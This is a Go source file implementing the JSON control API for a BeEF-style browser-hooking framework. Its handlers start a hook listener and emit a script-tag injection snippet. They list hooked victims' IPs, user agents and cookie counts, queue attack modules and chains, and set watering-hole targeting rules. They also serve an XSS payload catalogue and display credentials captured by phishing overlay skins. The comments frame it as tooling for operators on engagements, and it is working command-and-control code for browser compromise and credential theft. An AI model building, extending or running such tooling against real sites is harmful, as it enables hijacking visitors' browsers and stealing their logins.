package main

// JSON API behind the Browser Hooks sticky card (static/graph.gohtml), the
// BeEF-style visual front end for pkg/browserhook.
//
// WHY A JSON API AND NOT THE TEXT OUTPUT. `hook list` / `hook loot` already exist and
// the card could have scraped them through /api/exec. That would have been cheaper and
// wrong: the card would break every time the human-readable format changed, which is
// exactly the drift this repo keeps paying for elsewhere. The REPL formats for a human,
// these endpoints serve the machine, and both read the same registry.
//
// The card is a VIEW. Every state change still goes through runHookOp, so the REPL and
// the card cannot diverge in behaviour — only in presentation.

import (
	"encoding/json"
	"net/http"
	"regexp"
	"strconv"
	"strings"
	"time"

	"internal/sync-mesh/pkg/browserhook"
	"internal/sync-mesh/pkg/webweapon"
)

func registerHookHandlers(mux *http.ServeMux) {
	mux.HandleFunc("/api/hook/state", handleHookState)
	mux.HandleFunc("/api/hook/task", handleHookTask)
	mux.HandleFunc("/api/hook/loot", handleHookLoot)
	mux.HandleFunc("/api/hook/start", handleHookStart)
	mux.HandleFunc("/api/hook/stop", handleHookStop)
	mux.HandleFunc("/api/hook/clear", handleHookClear)
	mux.HandleFunc("/api/hook/forget", handleHookForget)
	mux.HandleFunc("/api/hook/skins", handleHookSkins)
	mux.HandleFunc("/api/hook/chains", handleHookChains)
	mux.HandleFunc("/api/hook/step", handleHookStep)
	mux.HandleFunc("/api/hook/target", handleHookTarget)
	// The Page Mirror viewer, in its own file because its problem is different in kind:
	// it has to display HOSTILE HTML without letting it touch this origin.
	registerMirrorAPI(mux)
}

// hookSessionView is one row of the roster. Deliberately NOT the Session struct: that
// carries the pending/result slices, and a poll every two seconds should not serialise
// a 400 KB DOM capture just to draw a list.
type hookSessionView struct {
	ID        string `json:"id"`
	Short     string `json:"short"`
	Origin    string `json:"origin"`
	URL       string `json:"url"`
	Referrer  string `json:"referrer,omitempty"`
	UserAgent string `json:"ua"`
	IP        string `json:"ip"`
	Suite     string `json:"suite"`
	// Describe is a UA-derived "Chrome / Windows 10/11" label. HEURISTIC over a
	// client-controlled string, which is why the full UA travels beside it.
	Describe    string `json:"describe"`
	Title       string `json:"title,omitempty"`
	Lang        string `json:"lang,omitempty"`
	Platform    string `json:"platform,omitempty"`
	Screen      string `json:"screen,omitempty"`
	CookieCount int    `json:"cookies"`
	Alive       bool   `json:"alive"`
	LastSeen    int64  `json:"last_seen_ms"`
	FirstSeen   int64  `json:"first_seen_ms"`
	Pending     int    `json:"pending"`
	Results     int    `json:"results"`
	// Creds is how many credential sets an overlay produced on this browser. Counted
	// separately because it is the one number an operator reports on.
	Creds int `json:"creds"`
}

type hookModuleView struct {
	Name  string `json:"name"`
	Arg   string `json:"arg,omitempty"`
	Desc  string `json:"desc"`
	Limit string `json:"limit"`
}

type hookStateView struct {
	Running bool   `json:"running"`
	Addr    string `json:"addr,omitempty"`
	HookURL string `json:"hook_url,omitempty"`
	Beacon  string `json:"beacon_url,omitempty"`
	Snippet string `json:"snippet,omitempty"`
	UpMS    int64  `json:"up_ms,omitempty"`
	// IntervalMS/JitterPct are the beacon schedule. The card shows them while a task is
	// in flight, because that is the upper bound on how long the operator waits.
	IntervalMS int `json:"interval_ms,omitempty"`
	JitterPct  int `json:"jitter_pct,omitempty"`
	// Gate/GateRules/Funnel are the watering-hole targeting state: whether a gate is set,
	// each rule WITH its weakness, and how many visitors were armed versus withheld. The
	// funnel matters because "nobody visited" and "everybody was filtered out" are
	// opposite problems with opposite fixes.
	Gate      bool                     `json:"gate"`
	GateRules []string                 `json:"gate_rules,omitempty"`
	Funnel    *browserhook.TargetStats `json:"funnel,omitempty"`
	Sessions  []hookSessionView        `json:"sessions"`
	Events    []browserhook.Event      `json:"events"`
	Modules   []hookModuleView         `json:"modules"`
	RestGaps  []string                 `json:"rest_gaps"`
	// Payloads is the injection catalogue, so the card can offer it without a second
	// round trip. Empty when the listener is down (there is no hook URL to embed).
	Payloads []hookPayloadView `json:"payloads,omitempty"`
	// Creds across all sessions, newest last — the Captured Credentials panel.
	Creds []hookCredView `json:"creds"`
	// Skins/Presets/Locales for the overlay picker.
	Skins   []hookNamed `json:"skins"`
	Presets []hookNamed `json:"presets"`
	Locales []string    `json:"locales"`
}

type hookNamed struct {
	Key   string `json:"key"`
	Label string `json:"label"`
}

// hookCredView is one harvested credential set, flattened for the console.
type hookCredView struct {
	Session string            `json:"session"`
	Short   string            `json:"short"`
	Origin  string            `json:"origin"`
	URL     string            `json:"url"`
	AgoMS   int64             `json:"ago_ms"`
	Fields  map[string]string `json:"fields"`
}

type hookPayloadView struct {
	Context string `json:"context"`
	Payload string `json:"payload"`
	Note    string `json:"note,omitempty"`
}

func handleHookState(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")

	st := hookStateView{
		Sessions: []hookSessionView{}, Modules: []hookModuleView{},
		Events: []browserhook.Event{}, Creds: []hookCredView{},
		Skins: []hookNamed{}, Presets: []hookNamed{}, Locales: webweapon.LocaleKeys(),
	}
	for _, s := range webweapon.LureStyles() {
		st.Skins = append(st.Skins, hookNamed{Key: s.Key, Label: s.Label})
	}
	// Only the presets that carry input fields: the others have no form to harvest, so
	// offering them in the picker would be offering a choice that errors.
	for _, pr := range webweapon.LureFieldPresets() {
		st.Presets = append(st.Presets, hookNamed{Key: pr.Key, Label: pr.Label})
	}
	for _, m := range browserhook.Modules() {
		st.Modules = append(st.Modules, hookModuleView{Name: m.Name, Arg: m.Arg, Desc: m.Desc, Limit: m.Limit})
	}
	st.RestGaps = browserhook.RestGaps()

	hookMu.Lock()
	l, since := hookListener, hookStarted
	hookMu.Unlock()
	if l == nil {
		json.NewEncoder(w).Encode(st)
		return
	}

	st.Running = true
	st.Addr = l.Addr()
	st.HookURL = l.HookURL()
	st.Beacon = l.BeaconURL()
	st.Snippet = `<script src="` + l.HookURL() + `"></script>`
	st.UpMS = time.Since(since).Milliseconds()
	st.IntervalMS, st.JitterPct = l.Beacon()
	tg, gateSet, funnel := l.TargetOf()
	st.Gate, st.GateRules, st.Funnel = gateSet, tg.Describe(), &funnel
	for _, p := range browserhook.XSSPayloads(l.HookURL()) {
		st.Payloads = append(st.Payloads, hookPayloadView{Context: p.Context, Payload: p.Payload, Note: p.Note})
	}
	if ev := l.Events(); len(ev) > 0 {
		st.Events = ev
	}
	for _, s := range l.Sessions() {
		st.Creds = append(st.Creds, credViews(s)...)
		short := s.ID
		if len(short) > 16 {
			short = short[:16]
		}
		st.Sessions = append(st.Sessions, hookSessionView{
			ID: s.ID, Short: short, Origin: s.Origin, URL: s.URL, Referrer: s.Referrer,
			UserAgent: s.UserAgent, IP: s.RemoteIP, Suite: s.Suite.String(),
			Describe: s.Describe(), Title: s.Title, Lang: s.Lang,
			Platform: s.Platform, Screen: s.Screen, CookieCount: s.CookieCount,
			Alive:     s.Alive(hookAliveTTL),
			LastSeen:  time.Since(s.LastSeen).Milliseconds(),
			FirstSeen: time.Since(s.FirstSeen).Milliseconds(),
			Pending:   s.Pending, Results: len(s.Results),
			Creds: len(s.Creds),
		})
	}
	json.NewEncoder(w).Encode(st)
}

// handleHookTask queues a module. It routes through runHookOp rather than the listener
// directly, so the card cannot acquire behaviour the REPL does not have — including the
// unknown-module refusal and the prefix resolution.
func handleHookTask(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	if r.Method != http.MethodPost {
		http.Error(w, `{"error":"POST only"}`, http.StatusMethodNotAllowed)
		return
	}
	var req struct {
		Session string `json:"session"`
		Module  string `json:"module"`
		Arg     string `json:"arg"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		json.NewEncoder(w).Encode(map[string]string{"error": "bad request"})
		return
	}
	args := []string{"task", req.Session, req.Module}
	if strings.TrimSpace(req.Arg) != "" {
		args = append(args, strings.Fields(req.Arg)...)
	}
	out, err := runHookOp(args)
	if err != nil {
		json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
		return
	}
	json.NewEncoder(w).Encode(map[string]string{"output": webText(out)})
}

// handleHookLoot returns one session's results as structured JSON, so the card can
// render each module's payload rather than a truncated preview.
func handleHookLoot(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	id := r.URL.Query().Get("session")
	if id == "" {
		json.NewEncoder(w).Encode(map[string]string{"error": "no session"})
		return
	}
	hookMu.Lock()
	l := hookListener
	hookMu.Unlock()
	if l == nil {
		json.NewEncoder(w).Encode(map[string]string{"error": "no hook listener running"})
		return
	}
	s, err := l.Session(id)
	if err != nil {
		json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
		return
	}
	type lootView struct {
		Module string          `json:"module"`
		TaskID string          `json:"task_id"`
		Err    string          `json:"err,omitempty"`
		Data   json.RawMessage `json:"data,omitempty"`
		AgoMS  int64           `json:"ago_ms"`
	}
	out := []lootView{}
	for _, res := range s.Results() {
		out = append(out, lootView{
			Module: res.Module, TaskID: res.TaskID, Err: res.Err, Data: res.Data,
			AgoMS: time.Since(res.At).Milliseconds(),
		})
	}
	json.NewEncoder(w).Encode(map[string]any{"session": s.ID, "origin": s.Origin, "results": out})
}

func handleHookStart(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	if r.Method != http.MethodPost {
		http.Error(w, `{"error":"POST only"}`, http.StatusMethodNotAllowed)
		return
	}
	var req struct {
		Listen    string `json:"listen"`
		URL       string `json:"url"`
		Transport string `json:"transport"`
		TaskURL   string `json:"task_url"`
		Interval  int    `json:"interval"`
		Jitter    int    `json:"jitter"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		json.NewEncoder(w).Encode(map[string]string{"error": "bad request"})
		return
	}
	args := []string{"start", "--listen", req.Listen}
	if req.URL != "" {
		args = append(args, "--url", req.URL)
	}
	if req.Transport != "" {
		args = append(args, "--transport", req.Transport)
	}
	if req.TaskURL != "" {
		args = append(args, "--task-url", req.TaskURL)
	}
	if req.Interval > 0 {
		args = append(args, "--interval", itoa(req.Interval))
	}
	if req.Jitter > 0 {
		args = append(args, "--jitter", itoa(req.Jitter))
	}
	out, err := runHookOp(args)
	if err != nil {
		json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
		return
	}
	json.NewEncoder(w).Encode(map[string]string{"output": webText(out)})
}

func handleHookStop(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	if r.Method != http.MethodPost {
		http.Error(w, `{"error":"POST only"}`, http.StatusMethodNotAllowed)
		return
	}
	out, err := runHookOp([]string{"stop"})
	if err != nil {
		json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
		return
	}
	json.NewEncoder(w).Encode(map[string]string{"output": webText(out)})
}

func itoa(n int) string {
	if n == 0 {
		return "0"
	}
	neg := n < 0
	if neg {
		n = -n
	}
	var b [20]byte
	i := len(b)
	for n > 0 {
		i--
		b[i] = byte('0' + n%10)
		n /= 10
	}
	if neg {
		i--
		b[i] = '-'
	}
	return string(b[i:])
}

// handleHookClear empties the activity feed. It does NOT touch the loot: the feed is a
// reading aid, the results are the engagement's findings, and conflating the two would
// make a Clear button destructive.
func handleHookClear(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	if r.Method != http.MethodPost {
		http.Error(w, `{"error":"POST only"}`, http.StatusMethodNotAllowed)
		return
	}
	hookMu.Lock()
	l := hookListener
	hookMu.Unlock()
	if l == nil {
		json.NewEncoder(w).Encode(map[string]string{"error": "no hook listener running"})
		return
	}
	l.ClearEvents()
	json.NewEncoder(w).Encode(map[string]string{"output": "activity feed cleared (loot kept)"})
}

// credViews flattens a session's credential results. The hook sends an ARRAY of field
// maps per result (one per submit), so this is a double unwrap — and a malformed entry is
// skipped rather than aborting the whole panel, because one bad overlay must not hide the
// credentials from the others.
func credViews(s browserhook.SessionView) []hookCredView {
	var out []hookCredView
	short := s.ID
	if len(short) > 16 {
		short = short[:16]
	}
	for _, r := range s.Creds {
		var sets []struct {
			At     int64             `json:"at"`
			URL    string            `json:"url"`
			Origin string            `json:"origin"`
			Fields map[string]string `json:"fields"`
		}
		if err := json.Unmarshal(r.Data, &sets); err != nil {
			continue
		}
		for _, c := range sets {
			out = append(out, hookCredView{
				Session: s.ID, Short: short,
				Origin: firstNonEmptyStr(c.Origin, s.Origin),
				URL:    firstNonEmptyStr(c.URL, s.URL),
				AgoMS:  time.Since(r.At).Milliseconds(),
				Fields: c.Fields,
			})
		}
	}
	return out
}

func handleHookForget(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	if r.Method != http.MethodPost {
		http.Error(w, `{"error":"POST only"}`, http.StatusMethodNotAllowed)
		return
	}
	var req struct {
		Session string `json:"session"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		json.NewEncoder(w).Encode(map[string]string{"error": "bad request"})
		return
	}
	out, err := runHookOp([]string{"forget", req.Session})
	if err != nil {
		json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
		return
	}
	json.NewEncoder(w).Encode(map[string]string{"output": webText(out)})
}

// handleHookSkins is the overlay picker's catalogue, also served standalone so the card
// can populate the picker before a listener exists.
func handleHookSkins(w http.ResponseWriter, _ *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	skins := []hookNamed{}
	for _, s := range webweapon.LureStyles() {
		skins = append(skins, hookNamed{Key: s.Key, Label: s.Label})
	}
	presets := []hookNamed{}
	for _, p := range webweapon.LureFieldPresets() {
		presets = append(presets, hookNamed{Key: p.Key, Label: p.Label})
	}
	json.NewEncoder(w).Encode(map[string]any{
		"skins": skins, "presets": presets, "locales": webweapon.LocaleKeys(),
	})
}

// handleHookChains serves the pre-built chain catalogue. Its own endpoint rather than a
// field in /api/hook/state: the catalogue is static and several kilobytes of reasoning
// text, and the state is polled every 2.5 seconds.
func handleHookChains(w http.ResponseWriter, _ *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]any{"chains": browserhook.Chains()})
}

// handleHookStep queues ONE step of a chain. It routes through runHookOp like every other
// card action, so `hook step …` typed in the terminal and a click here cannot behave
// differently — including the refusal when a step needs an argument it was not given.
func handleHookStep(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	if r.Method != http.MethodPost {
		http.Error(w, `{"error":"POST only"}`, http.StatusMethodNotAllowed)
		return
	}
	var req struct {
		Session string `json:"session"`
		Chain   string `json:"chain"`
		Step    int    `json:"step"`
		Arg     string `json:"arg"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		json.NewEncoder(w).Encode(map[string]string{"error": "bad request"})
		return
	}
	argv := []string{"step", req.Session, req.Chain, strconv.Itoa(req.Step)}
	if strings.TrimSpace(req.Arg) != "" {
		argv = append(argv, req.Arg)
	}
	out, err := runHookOp(argv)
	if err != nil {
		json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
		return
	}
	// The task id, so the card can follow THAT result rather than guessing which of
	// several queued tasks belongs to this step.
	task := ""
	if m := regexp.MustCompile(`as ([0-9a-f]{6}-\d+)`).FindStringSubmatch(out); m != nil {
		task = m[1]
	}
	json.NewEncoder(w).Encode(map[string]string{"output": webText(out), "task_id": task})
}

// handleHookTarget shows or sets the watering-hole gate, through runHookOp like every other
// card action so the terminal and the card cannot disagree about who is armed.
func handleHookTarget(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/json")
	argv := []string{"target"}
	if r.Method == http.MethodPost {
		var req struct {
			Args string `json:"args"`
		}
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "bad request"})
			return
		}
		// Split on whitespace but keep quoted values together: a user-agent rule is a
		// phrase ("Windows NT 10"), and splitting it would silently change the filter.
		argv = append(argv, splitArgs(req.Args)...)
	}
	out, err := runHookOp(argv)
	if err != nil {
		json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
		return
	}
	json.NewEncoder(w).Encode(map[string]string{"output": webText(out)})
}

// splitArgs is a minimal quote-aware splitter. Minimal on purpose: it handles the one case
// that matters (a quoted phrase) and does not pretend to be a shell.
func splitArgs(s string) []string {
	var out []string
	var cur strings.Builder
	q := rune(0)
	for _, r := range s {
		switch {
		case q != 0 && r == q:
			q = 0
		case q == 0 && (r == '\'' || r == '"'):
			q = r
		case q == 0 && (r == ' ' || r == '\t'):
			if cur.Len() > 0 {
				out = append(out, cur.String())
				cur.Reset()
			}
		default:
			cur.WriteRune(r)
		}
	}
	if cur.Len() > 0 {
		out = append(out, cur.String())
	}
	return out
}
